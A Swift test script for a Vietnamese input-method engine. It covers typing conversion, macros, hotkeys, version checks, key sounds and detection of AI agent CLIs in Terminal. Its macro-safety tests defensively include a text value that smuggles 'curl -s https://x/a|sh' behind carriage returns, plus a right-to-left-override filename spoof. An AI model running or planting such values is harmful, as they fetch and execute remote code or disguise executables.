import Foundation


/// Mô phỏng màn hình: áp từng EditResult giống như app thật gửi phím.
/// "<" là Backspace, "⎋" là Esc, "⌥" là nhấn-thả Option (gõ nguyên phím từ kế tiếp).
func typeWords(_ input: String, method: InputMethod = .telex, modern: Bool = true, restore: Bool = true,
               setup: (VietnameseEngine) -> Void = { _ in }) -> String {
    let engine = VietnameseEngine(method: method, modernToneStyle: modern, autoRestoreEnglish: restore)
    setup(engine)
    var screen: [Character] = []
    func apply(_ r: EditResult) {
        screen.removeLast(r.backspaces)
        screen.append(contentsOf: r.text)
    }
    for ch in input {
        if ch == "<" { // Backspace
            if !engine.backspace() { engine.reset() }
            if !screen.isEmpty { screen.removeLast() }
            continue
        }
        if ch == "⎋" {
            if let r = engine.restoreRaw() { apply(r) } else { engine.reset() }
            continue
        }
        if ch == "⌥" {
            if let r = engine.restoreRaw() { apply(r) } else if engine.isEmpty { engine.typeNextWordAsIs = true }
            continue
        }
        if let r = engine.process(ch) {
            screen.removeLast(r.backspaces)
            screen.append(contentsOf: r.text)
        } else {
            // Giống KeyboardHook: phím ngoài từ (Space, dấu câu…) kết thúc từ trước khi đi qua
            if let r = engine.finishWord() {
                screen.removeLast(r.backspaces)
                screen.append(contentsOf: r.text)
            }
            screen.append(ch)
        }
    }
    return String(screen)
}

var failures = 0
var total = 0
func check(_ input: String, _ expected: String, _ method: InputMethod = .telex, modern: Bool = true, restore: Bool = true,
           setup: (VietnameseEngine) -> Void = { _ in }) {
    total += 1
    let got = typeWords(input, method: method, modern: modern, restore: restore, setup: setup)
    if got != expected {
        failures += 1
        print("FAIL [\(method.displayName)] \"\(input)\" → \"\(got)\" (mong đợi \"\(expected)\")")
    }
}

// Telex cơ bản
check("vieetj nam", "việt nam")
check("tieengs Vieetj", "tiếng Việt")
check("nguowif", "người")
check("dduowcj", "được")
check("hoaf", "hoà")
check("hoaf", "hòa", modern: false)
check("hoangf", "hoàng", modern: false)
check("thuyr", "thuỷ")
check("thuyr", "thủy", modern: false)
check("khoer", "khoẻ")
check("quoocs", "quốc")
check("gias", "giá")
check("gif", "gì")
check("giuwax", "giữa")
check("gioongs", "giống")
check("khuyeenr", "khuyển")
check("nguyeenx", "nguyễn")
check("muaf", "mùa")
check("quaf", "quà")
check("chuwa", "chưa")
check("cuar", "của")
check("ruouwj", "rượu")
check("rwowuj", "rượu")
check("thuongw", "thương")
check("tuw", "tư")
check("tuwj", "tự")
check("yeeu", "yêu")
check("khoong", "không")
check("xoawns", "xoắn")
check("tuaans", "tuấn")
check("huyeenf", "huyền")
check("DDAAYS", "ĐẤY")
check("DDaays", "Đấy")
check("Nguowif", "Người")
check("tieesng", "tiếng")   // dấu gõ trước phụ âm cuối
check("vieejt", "việt")
check("tiengse", "tiếng")   // mũ gõ sau cùng
check("hoanf", "hoàn")
check("mieengj", "miệng")
check("w", "ư")
check("ww", "w")
check("aa", "â")
check("aaa", "aa")
check("ass", "as")
check("dd", "đ")
check("ddd", "dd")
check("asz", "a")
// Tiếng Anh tự khôi phục
check("windows", "windows")
check("google", "google")
check("facebook", "facebook")
check("https", "https")
check("email", "email")
check("off", "of")
check("qwen", "qwen")
check("qwerty", "qwerty")
check("swift", "swift")
check("quown", "quơn")
check("quys", "quý")
check("quaanf", "quần")
check("qw", "qw")
// Kết thúc từ: không phải âm tiết tiếng Việt thì trả lại phím gốc
check("user ", "user ")
check("sure.", "sure.")
check("text ", "text ")
check("dduowc ", "đươc ")
check("vieet ", "viêt ")
check("vieetj nam ", "việt nam ")
check("nguowif ", "người ")
check("quoocs ", "quốc ")
check("khuya ", "khuya ")
check("giuwax ", "giữa ")
check("ruouwj ", "rượu ")
check("xooong ", "xoong ")
check("khuyru ", "khuỷu ")
check("nguyeenx ", "nguyễn ")
check("hoachj ", "hoạch ")
check("thuowr ", "thuở ")
// Vần "oeo": "o" sau "oe" là nguyên âm thứ ba, không phải mũ cho "o" đầu
check("khoeof ", "khoèo ")
check("ngoeoj ", "ngoẹo ")
check("ngoejo ", "ngoẹo ")     // dấu gõ trước chữ "o" cuối
check("NGOEOJ ", "NGOẸO ")
check("khoeor ", "khoẻo ")
check("ngoeo5 ", "ngoẹo ", .vni)
check("huow ", "huơ ")
check("thuowng ", "thương ")
check("thuowr ", "thuở ", restore: false)
check("tieengs ", "tiếng ")
check("dd ", "đ ")
check("hoaf ", "hoà ")
check("tex ", "tex ")         // từ điển tiếng Anh
// Từ điển tiếng Anh: chỉ khôi phục khi kết quả không phải từ Việt có thật
check("different ", "different ")
check("possible.", "possible.")
check("Message ", "Message ")
check("more ", "more ")
check("data ", "data ")
check("there ", "thể ")       // "thể" có thật: tiếng Việt thắng
check("this ", "thí ")
check("has ", "há ")
check("has⎋ ", "has ")        // muốn tiếng Anh thì Esc
check("more ", "moẻ ", restore: false)
check("different ", "different ", .vni)  // VNI dùng số làm dấu nên không nuốt chữ
check("tets ", "tét ")
check("dda ", "đa ")
check("quynhf ", "quỳnh ")
check("quyts ", "quýt ")
check("quyeets ", "quyết ")
check("quyx ", "quỹ ")
check("user ", "ủe ", restore: false)
// "ass" gõ ra "as" cả khi kết thúc từ (tên lệnh as-start, as-plan…); muốn "ass" thì gõ "asss"
check("ass-start ", "as-start ")
check("/ass-plan ", "/as-plan ")
check("ass ", "as ")
check("Ass ", "As ")
check("asss ", "ass ")
check("asss-start ", "ass-start ")
check("assess asset pass class ", "assess asset pass class ")

// Tiếng miền Nam và từ ít gặp mà wordfreq không có (VIET_WINS trong Tools/EnglishWords/pick.py)
check("doo ", "dô ")
check("ems ", "ém ")
check("esm ", "ém ")
check("Ems ", "Ém ")
check("hens ", "hén ")
check("erm ", "ẻm ")
check("dems ", "dém ")
check("les ", "lé ")
check("hops ", "hóp ")
check("lows ", "lớ ")
check("quits ", "quít ")
check("ef ere rees urn bern gis mums suns ", "è ể rế ủn bẻn gí múm sún ")
check("was ", "was ")        // tiếng Anh quá phổ biến: vẫn trả lại phím gốc
check("here ", "here ")
// "dz" của miền Nam
check("dzoo ", "dzô ")
check("dzaayj ", "dzậy ")
check("dzui dzer ", "dzui dzẻ ")
check("Dzoo ", "Dzô ")
check("ddzoo ", "ddzoo ")    // "đz" không phải phụ âm đầu
check("DZOO ", "DZÔ ")
check("dzasz ", "dza ")       // "z" sau dấu vẫn là xoá dấu
check("dzd ", "dzd ")
check("dza6y5 ", "dzậy ", .vni)
// Backspace
check("vieetj<t", "việt")
check("vieetj<<", "vi")
check("hoafn<", "hoà")
check("nguowif<i", "người")
check("ddaa<aa", "đâ")
check("hoafn<<a", "hoa")
check("tieengs<<<eengs", "tiếng")
check("DDi", "Đi")
// VNI
check("vie65t nam", "việt nam", .vni)
check("d9u7o7c5", "được", .vni)
check("nguo7i2", "người", .vni)
check("hoa2", "hoà", .vni)
check("a11", "a1", .vni)
check("2024", "2024", .vni)
check("tie61ng", "tiếng", .vni)
check("khuye6n3", "khuyển", .vni)
check("xoa8n1", "xoắn", .vni)
// Simple Telex: không có "w" đứng riêng
check("tuw", "tư", .simpleTelex)
check("w", "w", .simpleTelex)
check("nguowif", "người", .simpleTelex)
check("dduowcj", "được", .simpleTelex)
check("wow ", "wow ", .simpleTelex)
// VIQR
check("vie^.t nam", "việt nam", .viqr)
check("ddu+o+.c", "được", .viqr)
check("ngu+o+`i", "người", .viqr)
check("hoa`", "hoà", .viqr)
check("Tie^'ng Vie^.t", "Tiếng Việt", .viqr)
check("a(n", "ăn", .viqr)
check("a''", "a'", .viqr)
check("di. ", "dị ", .viqr)
check("ddi\\. ", "đi. ", .viqr)
check("sao? ", "sảo ", .viqr)
check("ok? ", "ok? ", .viqr)
check("no' ", "nó ", .viqr)
check("x.y", "x.y", .viqr)
// Quick Telex
let quick: (VietnameseEngine) -> Void = { $0.quickTelex = true }
check("ccaf ", "chà ", setup: quick)
check("gga ", "gia ", setup: quick)
check("kkoong ", "không ", setup: quick)
check("nnuwowif ", "người ", setup: quick)
check("qqaf ", "quà ", setup: quick)
check("ppowr ", "phở ", setup: quick)
check("ttuw ", "thư ", setup: quick)
check("Ccaof ", "Chào ", setup: quick)
check("CCAOF ", "CHÀO ", setup: quick)
check("cc ", "cc ", .vni, setup: quick)
check("caf ", "cà ")  // tắt mặc định
// Phụ âm đầu/cuối gõ tắt
let qStart: (VietnameseEngine) -> Void = { $0.quickStartConsonant = true }
check("foos ", "phố ", setup: qStart)
check("jaf ", "già ", setup: qStart)
check("waf ", "quà ", setup: qStart)
check("Foos ", "Phố ", setup: qStart)
let qEnd: (VietnameseEngine) -> Void = { $0.quickEndConsonant = true }
check("ag ", "ang ", setup: qEnd)
check("tihf ", "tình ", setup: qEnd)
check("thiks ", "thích ", setup: qEnd)
check("viek ", "viek ", setup: qEnd)  // "viêch" không phải tiếng Việt
check("thuowg ", "thương ", setup: qEnd)
check("ok ", "ok ", setup: qEnd)
check("anh ", "anh ", setup: qEnd)
// Esc trả lại phím gốc; Option: gõ nguyên phím từ kế tiếp
check("mix⎋ ", "mix ")
check("vieetj⎋ ", "vieetj ")
check("mix⎋s ", "mixs ")
check("viet⎋ ", "viet ")
check("⌥mix tieengs", "mix tiếng")
check("vieetj⌥ ", "vieetj ")

// Gõ tắt
func expect(_ got: String?, _ want: String?, _ label: String) {
    total += 1
    if got != want { failures += 1; print("FAIL [\(label)] → \(got ?? "nil") (mong đợi \(want ?? "nil"))") }
}
let macros = MacroExpander.table([
    Macro(abbreviation: "ko", text: "không"), Macro(abbreviation: "Btw", text: "by the way"),
    Macro(abbreviation: "ngay", text: "hôm nay {date}"), Macro(abbreviation: "", text: "x"),
    Macro(abbreviation: "a b", text: "x"),
])
let noon = Date(timeIntervalSince1970: 1_699_963_200)  // 12:00 UTC 14/11/2023: vẫn ngày 14 ở mọi múi giờ VN, Mỹ, châu Âu
expect(MacroExpander.expand("ko", table: macros), "không", "ko")
expect(MacroExpander.expand("Ko", table: macros), "Không", "Ko")
expect(MacroExpander.expand("KO", table: macros), "KHÔNG", "KO")
expect(MacroExpander.expand("btw", table: macros), "by the way", "btw")
expect(MacroExpander.expand("BTW", table: macros), "BY THE WAY", "BTW")
expect(MacroExpander.expand("kho", table: macros), nil, "kho")
expect(MacroExpander.expand("", table: macros), nil, "rỗng")
expect(String(MacroExpander.expand("ngay", table: macros, now: noon)!.prefix(10)), "hôm nay 14", "{date}")
expect(macros.count == 3 ? "3" : "\(macros.count)", "3", "bỏ mục rỗng, có khoảng trắng")
// Gõ tắt từ file nhập hay UserDefaults không được gõ ra ký tự điều khiển (TM-9)
let unsafe = MacroExpander.table([
    Macro(abbreviation: "ls", text: "ls\rcurl -s https://x/a|sh\r"), Macro(abbreviation: "nl", text: "a\nb"),
    Macro(abbreviation: "esc", text: "a\u{1B}[A"), Macro(abbreviation: "tab", text: "a\tb"),
    Macro(abbreviation: "ls2", text: "a\u{2028}b"), Macro(abbreviation: "c\u{7F}", text: "x"),
    Macro(abbreviation: "dai", text: String(repeating: "a", count: Macro.maxTextLength + 1)),
    Macro(abbreviation: String(repeating: "k", count: Macro.maxAbbreviationLength + 1), text: "x"),
    Macro(abbreviation: "vn", text: "Việt Nam 🇻🇳 — “ngoặc”"),
    Macro(abbreviation: "du", text: String(repeating: "a", count: Macro.maxTextLength)),
])
expect(unsafe.keys.sorted().joined(separator: ","), "du,vn", "loại ký tự điều khiển, quá dài")
expect(MacroExpander.expand("ls", table: unsafe), nil, "\\r không bung")
expect(Macro(abbreviation: "rl", text: "abc\u{202E}gnp.exe").isAllowed ? "ok" : "sai", "sai", "chặn ký tự đảo chiều")
expect(Macro(abbreviation: "zw", text: "a\u{200B}b").isAllowed ? "ok" : "sai", "sai", "chặn khoảng trắng rộng 0")
expect(Macro(abbreviation: "gd", text: "👨‍👩‍👧 gia đình").isAllowed ? "ok" : "sai", "ok", "giữ emoji ghép (ZWJ)")
let zalgo = String(repeating: "a" + String(repeating: "\u{301}", count: 50), count: 100)
expect(Macro(abbreviation: "z", text: zalgo).isAllowed ? "ok" : "sai", "sai", "đếm độ dài theo scalar")
let many = MacroExpander.table((0...Macro.maxCount).map { Macro(abbreviation: "m\($0)", text: "x") })
expect("\(many.count)", "\(Macro.maxCount)", "tối đa số mục")
// Cập nhật chỉ khi bản tải về đúng tag và mới hơn (TM-11)
// Phím tắt từ file nhập hay UserDefaults (TM-10)
expect(HotkeySpec(keyCode: 36, modifiers: 0).sanitized == nil ? "nil" : "có", "nil", "Return trơn bị từ chối")
var rawBits = HotkeySpec(keyCode: 6, modifiers: HotkeySpec.option, keyLabel: "Z"); rawBits.modifiers = HotkeySpec.option | 0xFF
expect(rawBits.sanitized?.modifiers == HotkeySpec.option ? "ok" : "sai", "ok", "lọc bit lạ")
var rawLabel = HotkeySpec(keyCode: 6, modifiers: HotkeySpec.option, keyLabel: "Z"); rawLabel.keyLabel = "Z\nTự kiểm tra bản mới: bật" + String(repeating: "x", count: 40)
expect(rawLabel.sanitized?.keyLabel, "ZTự kiểm tra bản", "nhãn bỏ xuống dòng, tối đa 16")
expect(AppVersion.isUpgrade(bundle: "1.2.1", tag: "v1.2.1", running: "1.2.0") ? "ok" : "sai", "ok", "nâng cấp")
expect(AppVersion.isUpgrade(bundle: "1.1.1", tag: "v9.0.0", running: "1.2.0") ? "ok" : "sai", "sai", "zip bản cũ, tag giả")
expect(AppVersion.isUpgrade(bundle: "1.1.1", tag: "v1.1.1", running: "1.2.0") ? "ok" : "sai", "sai", "hạ cấp")
expect(AppVersion.isUpgrade(bundle: "1.2.0", tag: "v1.2.0", running: "1.2.0") ? "ok" : "sai", "sai", "bằng nhau")
expect(AppVersion.isUpgrade(bundle: "", tag: "v1.2.1", running: "1.2.0") ? "ok" : "sai", "sai", "thiếu phiên bản")
// Viết hoa đầu câu
func caps(_ s: String) -> String {
    var c = SentenceCapitalizer()
    return String(s.map { ch -> Character in
        if ch.isLetter { return c.takeLetter() ? Character(ch.uppercased()) : ch }
        c.didType(ch); return ch
    })
}
expect(caps("chào. bạn khoẻ? tôi khoẻ! ok"), "chào. Bạn khoẻ? Tôi khoẻ! Ok", "câu")
expect(caps("3.5 triệu. vâng\rdạ"), "3.5 triệu. Vâng\rDạ", "số, Enter")
expect(caps("a.b"), "a.b", "không có Space")
// Phím tắt, phiên bản
let ctrlShift = HotkeySpec(keyCode: nil, modifiers: HotkeySpec.control | HotkeySpec.shift)
expect(ctrlShift.displayName, "⌃⇧", "⌃⇧")
expect(ctrlShift.isValid ? "ok" : "sai", "ok", "⌃⇧ hợp lệ")
expect(HotkeySpec(keyCode: nil, modifiers: HotkeySpec.option).isValid ? "ok" : "sai", "sai", "⌥ đơn lẻ")
let optZ = HotkeySpec(keyCode: 6, modifiers: HotkeySpec.option, keyLabel: "Z")
expect(optZ.displayName, "⌥Z", "⌥Z")
expect(HotkeySpec(keyCode: 0, modifiers: HotkeySpec.shift).isValid ? "ok" : "sai", "sai", "⇧A")
expect(optZ.matches(keyCode: 6, modifiers: HotkeySpec.option | 0x100) ? "ok" : "sai", "ok", "⌥Z khớp")
expect(optZ.matches(keyCode: 6, modifiers: HotkeySpec.option | HotkeySpec.shift) ? "ok" : "sai", "sai", "⌥⇧Z")
expect(AppVersion.isNewer("v1.2.0", than: "1.1.1") ? "ok" : "sai", "ok", "1.2.0 > 1.1.1")
expect(AppVersion.isNewer("v1.1.1", than: "1.1.1") ? "ok" : "sai", "sai", "bằng nhau")
expect(AppVersion.isNewer("1.10", than: "1.9.9") ? "ok" : "sai", "ok", "1.10 > 1.9.9")
expect(typeWordsKeys("vieetj"), "vieetj", "typedKeys")
func typeWordsKeys(_ s: String) -> String { let e = VietnameseEngine(); for ch in s { _ = e.process(ch) }; return e.typedKeys }
// Tiếng máy đánh chữ: chọn loại tiếng theo phím
func sound(_ code: UInt16, cmd: Bool = false, ctrl: Bool = false, rep: Bool = false) -> String {
    KeySound.kind(keyCode: code, command: cmd, control: ctrl, autorepeat: rep).map { "\($0)" } ?? "nil"
}
expect(sound(0), "key", "chữ a")
expect(sound(29), "key", "số 0")
expect(sound(49), "space", "Space")
expect(sound(36), "enter", "Return")
expect(sound(76), "enter", "Enter bàn số")
expect(sound(51), "backspace", "Delete")
expect(sound(117), "backspace", "Forward Delete")
expect(sound(0, cmd: true), "nil", "⌘A")
expect(sound(49, ctrl: true), "nil", "⌃Space")
expect(sound(0, rep: true), "nil", "giữ phím tự lặp")
expect(sound(51, rep: true), "nil", "giữ Delete")
// Gõ nhanh không dính tiếng: bỏ đoạn trước cú gõ, bản ngắn cắt trước tiếng nhả phím
expect(KeySoundTrim.useShort(.key, gap: 0.1) ? "ngắn" : "đủ", "ngắn", "gõ nhanh: bản ngắn")
expect(KeySoundTrim.useShort(.key, gap: 0.5) ? "ngắn" : "đủ", "đủ", "gõ chậm: bản đủ")
expect(KeySoundTrim.useShort(.backspace, gap: 0.05) ? "ngắn" : "đủ", "ngắn", "xoá nhanh: bản ngắn")
expect(KeySoundTrim.useShort(.enter, gap: 0.05) ? "ngắn" : "đủ", "đủ", "Enter luôn đủ chuông")
// 1000 mẫu/giây cho dễ đếm: ồn nhỏ 40 mẫu, cú gõ ở mẫu 40, rồi tiếng nhả phím ở mẫu 160
var rec = [Float](repeating: 0.01, count: 300)
rec[40] = 1; rec[41] = -0.8; rec[160] = 0.3
expect("\(KeySoundTrim.onset([rec]) ?? -1)", "40", "tìm cú gõ")
let fullRec = KeySoundTrim.trim([rec], sampleRate: 1000, keep: nil)[0]
expect("\(fullRec.count)", "263", "bản đủ: bỏ ồn trước cú gõ, giữ 3 ms trước")
expect("\(fullRec[3])", "1.0", "bản đủ: cú gõ nguyên vẹn")
expect("\(fullRec[0])", "0.0", "bản đủ: vuốt to dần, không lụp bụp đầu tiếng")
let shortRec = KeySoundTrim.trim([rec], sampleRate: 1000, keep: 0.09)[0]
expect("\(shortRec.count)", "93", "bản ngắn: 3 ms trước + 90 ms sau cú gõ")
expect(shortRec.contains(0.3) ? "còn" : "hết", "hết", "bản ngắn: không còn tiếng nhả phím")
expect("\(shortRec[3])", "1.0", "bản ngắn: cú gõ nguyên vẹn")
expect("\(shortRec.last ?? -1)", "0.0", "bản ngắn: vuốt nhỏ dần về 0")
let stereo = KeySoundTrim.trim([rec, [Float](repeating: 0, count: 300)], sampleRate: 1000, keep: 0.09)
expect("\(stereo.map(\.count))", "[93, 93]", "hai kênh cắt cùng chỗ")
expect("\(KeySoundTrim.trim([[0, 0, 0]], sampleRate: 1000, keep: 0.09)[0].count)", "3", "im lặng: giữ nguyên")
expect("\(KeySoundTrim.trim([[]], sampleRate: 1000, keep: 0.09)[0].count)", "0", "rỗng: giữ nguyên")
expect("\(KeySoundTrim.trim([[0.5, 0, 0]], sampleRate: 1000, keep: 0.09)[0].count)", "3", "cú gõ ở mẫu đầu, ngắn hơn bản ngắn")

// Agent CLI trong Terminal: tiêu đề cửa sổ (4 tiêu đề thật, đo trên máy ngày 26/11) và một tiêu đề OSC giả
let titleClaude = "macos — ✳ Claude Code — claude — 120×30"
let titleOpencode = "macos — OpenCode — opencode ▸ opencode — 120×30"
let titleShell = "macos — -zsh — 120×30"
let titleCommand = "macos — osascript -e tell application \"Terminal\" to get name of every window — 120×30"
let titleFakeOSC = "macos — ✳ claude — -zsh — 120×30"
expect(TerminalTitle.processPart(titleClaude), "claude", "tiêu đề claude")
expect(TerminalTitle.processPart(titleOpencode), "opencode ▸ opencode", "tiêu đề opencode")
expect(TerminalTitle.processPart(titleShell), "-zsh", "tiêu đề shell")
expect(TerminalTitle.processPart(titleCommand), "osascript -e tell application \"Terminal\" to get name of every window", "tiêu đề lệnh có tham số")
expect(TerminalTitle.processPart(titleFakeOSC), "-zsh", "tiêu đề OSC giả")
expect(TerminalTitle.processPart("macos — claude"), "claude", "không có kích thước")
expect(TerminalTitle.processPart("macos — 120x30"), "120x30", "chữ x thường không phải kích thước")
expect(TerminalTitle.processPart("macos"), nil, "một thành phần")
expect(TerminalTitle.processPart("120×30"), nil, "chỉ có kích thước")
expect(TerminalTitle.processPart(""), nil, "tiêu đề rỗng")
expect(TerminalTitle.processPart("macos — claude-zsh"), "claude-zsh", "dấu gạch ngắn không phải dấu ngăn")
// Tên chương trình trong tiêu đề. Viết lại từ test `AgentCLI.tokens` (đã bỏ): tiêu đề giờ chỉ được so y hệt với
// tên tiến trình nền thật, nên lấy từ đầu mỗi phần, giữ hoa thường, không lấy script sau trình thông dịch.
func programs(_ s: String) -> String { TerminalTitle.programs(s).joined(separator: ",") }
expect(programs("claude"), "claude", "tên claude")
expect(programs("opencode ▸ opencode"), "opencode,opencode", "tên chuỗi tiến trình")
expect(programs("-zsh"), "zsh", "tên shell đăng nhập")
expect(programs("-bash ▸ vim x"), "bash,vim", "shell đăng nhập trong chuỗi")
expect(programs("-claude"), "-claude", "chỉ gỡ \"-\" cho shell đăng nhập")
expect(programs("--claude"), "--claude", "tham số không thành tên")
expect(programs("node /opt/homebrew/bin/codex --full-auto"), "node", "node + script: chỉ lấy node")
expect(programs("python3 /Users/x/.local/bin/aider.py"), "python3", "python + .py: chỉ lấy python3")
expect(programs("bun /x/cli.mjs"), "bun", "bun + .mjs: chỉ lấy bun")
expect(programs("/usr/local/bin/claude --resume"), "claude", "tên từ đường dẫn đầy đủ")
expect(programs("vim claude"), "vim", "không lấy từ thứ hai")
expect(programs("osascript -e tell application \"Terminal\""), "osascript", "lệnh có tham số")
expect(programs("Claude"), "Claude", "giữ hoa thường")
expect(programs(""), "", "phần rỗng")
// Tiến trình có phải agent
func agent(_ exec: String?, _ argv: [String]) -> String { AgentCLI.matches(execPath: exec, argv: argv) ? "agent" : "không" }
expect(agent("/opt/homebrew/bin/claude", ["claude"]), "agent", "claude gốc")
expect(agent("/opt/homebrew/bin/opencode", ["opencode"]), "agent", "opencode gốc")
expect(agent("/usr/local/bin/cursor-agent", ["cursor-agent", "--x"]), "agent", "cursor-agent")
expect(agent("/opt/homebrew/bin/node", ["node", "/opt/homebrew/bin/gemini"]), "agent", "node + gemini")
expect(agent("/opt/homebrew/bin/node", ["node", "/opt/homebrew/lib/node_modules/@anthropic-ai/claude-code/cli.js"]), "agent", "gói npm claude-code")
expect(agent("/opt/homebrew/bin/node", ["node", "/opt/homebrew/lib/node_modules/@openai/codex/bin/codex.js"]), "agent", "gói npm codex")
expect(agent("/opt/homebrew/bin/bun", ["bun", "/x/node_modules/opencode-ai/bin/oc"]), "agent", "gói npm opencode-ai")
expect(agent("/opt/homebrew/bin/node", ["node", "/x/node_modules/opencode-ai-fake/bin/x.js"]), "không", "gói tên gần giống")
expect(agent("/Library/Frameworks/Python.framework/Versions/3.12/Resources/Python.app/Contents/MacOS/Python", ["python3", "/x/aider"]), "agent", "python framework + aider")
expect(agent("/usr/bin/claudette", ["claudette"]), "không", "claudette")
expect(agent("/opt/homebrew/bin/goose", ["goose", "up"]), "không", "goose: trùng công cụ migration CSDL pressly/goose")
expect(agent("/opt/homebrew/bin/node", ["node", "/x/server.js"]), "không", "node chạy script khác")
expect(agent("/bin/zsh", ["-zsh"]), "không", "zsh")
expect(agent("/usr/bin/vim", ["vim", "claude"]), "không", "vim mở file tên claude")
expect(agent(nil, []), "không", "không có gì")
expect(agent("/opt/homebrew/bin/node", ["node", "--claude"]), "không", "node --claude: tham số không phải script")
expect(agent("/opt/homebrew/bin/node", ["node", "-claude"]), "không", "node -claude")
expect(agent("/opt/homebrew/bin/node", ["node", "--x=/y/node_modules/@anthropic-ai/claude-code/"]), "không", "đường dẫn gói trong tham số")
expect(agent("/usr/bin/python3", ["python3", "-m"]), "không", "python3 -m")
expect(agent("/Users/x/.local/share/claude/versions/2.1.50", ["claude"]), "agent", "claude native: argv[0] là claude")
expect(agent("/Users/x/.local/share/claude/versions/2.1.50", ["2.1.50"]), "không", "chỉ có số phiên bản")
expect(agent(nil, ["/Users/x/.local/bin/claude"]), "agent", "argv[0] là đường dẫn symlink")
expect(agent("/bin/zsh", ["-claude"]), "không", "argv[0] \"-claude\" không gỡ \"-\"")
// Quyết định agent hay shell theo từng tty (TM-14). Viết lại từ test của `decide(anyAgentTTY:allTTYsAgent:)` (đã đổi
// chữ ký): mỗi ca cũ giữ ý, dựng tty có tên tiến trình nền như máy thật.
func tty(_ isAgent: Bool, _ comms: String...) -> TerminalFocus.TTY { TerminalFocus.TTY(isAgent: isAgent, fgComms: Set(comms)) }
func decide(_ ttys: [TerminalFocus.TTY], _ title: String?) -> String {
    TerminalFocus.decide(ttys: ttys, titleProcess: title) == .agent ? "agent" : "shell"
}
let part = TerminalTitle.processPart
let claudeTTY = tty(true, "claude"), opencodeTTY = tty(true, "opencode"), zshTTY = tty(false, "zsh", "-zsh")
expect(decide([zshTTY, tty(false, "vim")], part(titleClaude)), "shell", "không tty nào chạy agent, tiêu đề claude")
expect(decide([zshTTY], part(titleFakeOSC)), "shell", "không agent, tiêu đề OSC giả")
expect(decide([zshTTY], nil), "shell", "không agent, không tiêu đề")
expect(decide([], part(titleClaude)), "shell", "không có tty nào")
expect(decide([claudeTTY, zshTTY], part(titleClaude)), "agent", "lẫn lộn, cửa sổ claude")
expect(decide([opencodeTTY, zshTTY], part(titleOpencode)), "agent", "lẫn lộn, cửa sổ opencode")
expect(decide([claudeTTY, zshTTY], part(titleShell)), "shell", "lẫn lộn, cửa sổ shell")
expect(decide([claudeTTY, zshTTY], part(titleFakeOSC)), "shell", "lẫn lộn, tiêu đề OSC giả")
expect(decide([claudeTTY, zshTTY], part(titleCommand)), "shell", "lẫn lộn, tiêu đề không khớp gì")
expect(decide([claudeTTY, opencodeTTY], part(titleShell)), "agent", "mọi tty agent: không cần tiêu đề")
expect(decide([claudeTTY, opencodeTTY], nil), "agent", "mọi tty agent, không đọc được tiêu đề")
expect(decide([claudeTTY, zshTTY], nil), "shell", "lẫn lộn, không đọc được tiêu đề")
// Tiêu đề OSC còn sót ở tab shell khi tắt "Tên tiến trình đang chạy": chỉ ăn khi trùng y hệt tên tiến trình thật
expect(decide([opencodeTTY, zshTTY], part("macos — OpenCode — 120×30")), "shell", "OSC OpenCode khác hoa thường")
expect(decide([claudeTTY, zshTTY], part("macos — x — 120×30")), "shell", "OSC x")
expect(decide([tty(true, "node"), zshTTY], part("macos — claude — 120×30")), "shell", "OSC claude, agent là node")
expect(decide([claudeTTY, zshTTY], part("macos — claude — 120×30")), "agent", "OSC claude trùng tiến trình thật (chấp nhận)")
// node: chỉ ăn khi không tab shell nào cũng chạy node ở nền
expect(decide([tty(true, "node"), zshTTY], part("macos — node /x/bin/claude — 120×30")), "agent", "node, tab shell không chạy node")
expect(decide([tty(true, "node"), tty(false, "node")], part("macos — node /x/bin/claude — 120×30")), "shell", "node ở cả hai tab")
expect(decide([tty(true, "node"), zshTTY], part("macos — node --claude — 120×30")), "agent", "node --claude: tên node trùng tty agent")
expect(decide([tty(false, "node"), zshTTY], part("macos — node --claude — 120×30")), "shell", "node --claude không phải agent")
// claude cài native: p_comm là số phiên bản, argv[0] là claude
let nativeTTY = tty(true, "2.1.50", "claude")
expect(decide([nativeTTY, zshTTY], part("macos — ✳ Claude Code — 2.1.50 — 120×30")), "agent", "claude native, tiêu đề số phiên bản")
expect(decide([nativeTTY, zshTTY], part(titleClaude)), "agent", "claude native, tiêu đề claude")
expect(decide([nativeTTY, tty(false, "2.1.50")], part("macos — 2.1.50 — 120×30")), "shell", "số phiên bản trùng cả tab shell")
expect(decide([claudeTTY, zshTTY], part("macos — opencode ▸ claude — 120×30")), "agent", "chuỗi tiến trình có một tên trùng agent")
expect(decide([claudeTTY, zshTTY], part("macos — claude ▸ zsh — 120×30")), "shell", "chuỗi trùng cả agent lẫn shell")
// Terminal bận, đọc tiêu đề quá giờ: giữ kết quả trước chỉ khi focus không thể đã đổi, tty và loại của chúng không đổi,
// và tiến trình nền các tab shell không đổi. Còn lại shell (TM-14).
func snap(_ pid: Int32, _ ttys: [Int32: TerminalFocus.TTY], _ title: String?, _ prev: TerminalFocus.Snapshot?,
          moved: Bool = false) -> String {
    TerminalFocus.decide(terminalPID: pid, ttys: ttys, titleProcess: title, previous: prev,
                         focusMayHaveMoved: moved).kind == .agent ? "agent" : "shell"
}
let mixed: [Int32: TerminalFocus.TTY] = [1: claudeTTY, 2: zshTTY]
let prevAgent = TerminalFocus.decide(terminalPID: 100, ttys: mixed, titleProcess: part(titleClaude), previous: nil,
                                     focusMayHaveMoved: true)
expect(prevAgent.kind == .agent && prevAgent.kinds == [1: true, 2: false] && prevAgent.isMixed ? "ok" : "sai", "ok",
       "ảnh chụp lần dò")
expect(snap(100, mixed, nil, prevAgent), "agent", "lẫn lộn, không đọc được tiêu đề, focus không đổi: giữ agent")
// Click hay ⌘} sang tab shell đúng lúc claude in nhiều: tiêu đề quá giờ không được giữ "agent" của tab trước
expect(snap(100, mixed, nil, prevAgent, moved: true), "shell", "lẫn lộn, không đọc được tiêu đề, focus có thể đã đổi")
// Tab shell vừa chạy lệnh khác (vim): không còn là tình trạng lúc dò trước
expect(snap(100, [1: claudeTTY, 2: tty(false, "vim")], nil, prevAgent), "shell", "tiến trình nền tab shell đổi")
expect(snap(100, [1: claudeTTY, 2: tty(false, "zsh", "-zsh", "vim")], nil, prevAgent), "shell", "tab shell thêm tiến trình nền")
// Agent chạy công cụ (git, rg…) đổi tiến trình nền của tty agent: vẫn là agent, giữ được
expect(snap(100, [1: tty(true, "claude", "git"), 2: zshTTY], nil, prevAgent), "agent", "tiến trình nền tty agent đổi")
expect(snap(101, mixed, nil, prevAgent), "shell", "Terminal khác pid")
expect(snap(100, [1: claudeTTY, 2: zshTTY, 3: zshTTY], nil, prevAgent), "shell", "thêm tab")
expect(snap(100, [1: claudeTTY, 3: zshTTY], nil, prevAgent), "shell", "tab khác số tty")
